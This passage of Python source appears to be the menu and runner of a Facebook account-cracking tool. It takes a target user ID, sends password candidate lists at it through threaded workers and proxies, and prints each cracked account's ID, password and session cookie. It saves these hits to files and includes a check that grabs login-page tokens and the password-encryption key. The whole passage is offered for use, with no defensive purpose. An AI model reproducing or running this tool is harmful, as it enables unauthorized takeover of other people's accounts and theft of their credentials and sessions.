    cfg = fb.Config(threads=threads, per_target_blocks=blocks, literal=False,
                    show_cookie=show_cookie)
    cfg.mode_name = mode_name
    run_single_job(uid, cands, pool, cfg, show_cookie, start_index)


def run_single_job(uid, cands, pool, cfg, show_cookie, start_index):
    cfile = fb.cookie_path()
    cpfile = fb.checkpoint_path()
    fb.clear_screen()
    fb.banner_logo()
    linex()
    print("%s<%s~~%s>%s TARGET UID    : %s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, uid))
    print("%s<%s~~%s>%s MODE          : %s%s  (%d combinations)" %
          (ORANGE, GREEN, ORANGE, BLUE, GREEN, cfg.mode_name, len(cands)))
    print("%s<%s~~%s>%s WORKERS       : %s%d" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, cfg.threads))
    print("%s<%s~~%s>%s OK/CP SAVED IN: %s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, fb.out_dir()))
    linex()

    runner = execute_run(cfg, uid, cands, start_index, pool, cfile, cpfile,
                         status_cb=draw_status)

    if runner.hits:
        clear_progress()

    print()
    linex()
    print("%s The process has completed" % WHITE)
    print("%s Total OK/CP : %s%d/%d%s" % (WHITE, GREEN, runner.ok, runner.cp, N))
    if show_cookie:
        for hit_ in runner.hits:
            print("%s[%s%s%s] %s|%s%s" % (GREEN, WHITE,
                                          "CP" if hit_["status"] == "CHECKPOINT" else "OK",
                                          GREEN, hit_["uid"], hit_["password"], N))
            print("%s    %s%s" % (WHITE, hit_["cookie_header"], N))
    print("%s ACCEPTED : %s" % (WHITE, cfile))
    print("%s 2FA/CP   : %s" % (WHITE, cpfile))
    linex()
    ask("%s Press enter to back " % WHITE)


def check_connection():
    linex()
    raw = ask("%s<%s~~%s>%s PROXY (Enter = direct) : %s" %
              (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
    pool = fb.ProxyPool([raw]) if raw else None
    proxy = pool.acquire() if pool else None
    try:
        sess, desc, ctx = fb.establish_session(fb.DEFAULT_ENGINE, proxy, "en-US,en;q=0.9")
    except Exception as e:
        linex()
        animation(" %s[×]%s CHECK FAILED : %s" % (RED, WHITE, e))
        ask("%s Press enter to back " % WHITE)
        return
    datr = fb.cookies_snapshot(sess).get("datr")
    linex()
    print("%s[%s✓%s]%s ENGINE : %s" % (WHITE, GREEN, WHITE, WHITE, desc))
    print("%s[%s✓%s]%s DATR   : %s" % (WHITE, GREEN, WHITE, WHITE, datr))
    print("%s[%s✓%s]%s LSD    : %s" % (WHITE, GREEN, WHITE, WHITE, ctx.get("lsd")))
    print("%s[%s✓%s]%s KEY    : id=%s curve25519=%s..." %
          (WHITE, GREEN, WHITE, WHITE, ctx.get("key_id"), (ctx.get("pub_key") or "")[:24]))
    linex()
    ask("%s Press enter to back " % WHITE)


def main_menu():
    while True:
        fb.clear_screen()
        fb.banner_logo()
        fb.info()
        print("%s~%s%s %s" % (GREEN, BLUE, fb.greeting_for_now(), fb._uname))
        print("%s~%s TODAY DATE  : %s%s" % (GREEN, BLUE, GREEN, fb.DATE))
        linex()
        print("%s<%s1%s> %sCRACK SINGLE FACEBOOK UID" % (ORANGE, GREEN, ORANGE, BLUE))
        print("%s<%s2%s> %sCHECK FACEBOOK REACHABLE (key test)" % (ORANGE, GREEN, ORANGE, BLUE))
        print("%s<%s0%s> %sEXIT CMD" % (ORANGE, GREEN, ORANGE, BLUE))
        linex()
        choice = choose()
        if choice == "1":
            crack_single()
        elif choice in ("2", "02"):
            check_connection()
        elif choice in ("0", "00"):
            animation("%s[✓] DONE - BYE %s" % (GREEN, fb._uname))
            sys.exit(0)
        else:
            linex()
            animation(" %s[×]%s OPTION NOT FOUND" % (RED, WHITE))
            time.sleep(0.8)


def main():
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

    if "--check" in sys.argv:
        pool = None
        try:
            sess, desc, ctx = fb.establish_session(fb.DEFAULT_ENGINE, None, "en-US,en;q=0.9")
        except Exception as e:
            raise SystemExit("[-] check failed: %s" % e)
        log("[+] engine %s | datr=%s | lsd=%s" %
            (desc, fb.cookies_snapshot(sess).get("datr"), ctx.get("lsd")))
        log("[+] password encryption key: id=%s curve25519=%s..." %
            (ctx.get("key_id"), (ctx.get("pub_key") or "")[:24]))
        log("[+] Facebook login reachable - everything looks good (no login attempted).")
        return

    missing = fb.missing_modules()
    if missing:
        fb.banner_logo()
        print("%s[!] missing modules: %s%s" % (RED, ", ".join(missing), N))
        print("%s    install them with:%s" % (YELLOW, N))
        for cmd in fb.setup_lines():
            print("      %s%s" % (WHITE, cmd))
        print()
        ask("%s Press enter to continue anyway " % WHITE)

    fb._uname = ask("%s WHAT IS YOUR NAME %s: %s" % (BLUE, GREEN, WHITE)).strip() or "FRIEND"
    while True:
        try:
            main_menu()
        except KeyboardInterrupt:
            print("\n%s[!] stopped by user (Ctrl+C).%s" % (RED, N))
            sys.exit(0)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] stopped by user (Ctrl+C).")
